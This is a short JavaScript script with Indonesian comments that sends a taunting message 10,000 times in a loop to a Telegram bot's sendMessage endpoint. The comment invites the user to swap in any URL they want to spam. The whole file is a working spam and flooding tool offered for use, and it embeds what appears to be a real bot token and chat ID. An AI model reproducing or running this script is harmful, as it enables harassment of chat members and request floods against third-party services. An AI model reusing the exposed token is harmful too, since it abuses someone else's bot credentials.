const TARGET = "https://api.telegram.org/bot8448627224:AAH-yfGcIglnMile1XSnAGnng7Jy4_K5xGo/sendMessage?parse_mode=markdown&chat_id=-5156552598&text="; // Replace URL ini dengan URL yang ingin kamu jadikan target spam wkwk
const PESAN = `
YAHAHAHAHAHAHAHAHAHAHAHAHAHA

HAYYYYYUUUUUUKKKKKKKKK`;

(async () => {
    const limit = 10000;

    for (let i = 1; i <= limit; i++) {
        await fetch(TARGET + PESAN).then((res) => {
            console.log(`Request ke-${i} berhasil dengan status: ${res.status}`);
        });
    }
})();
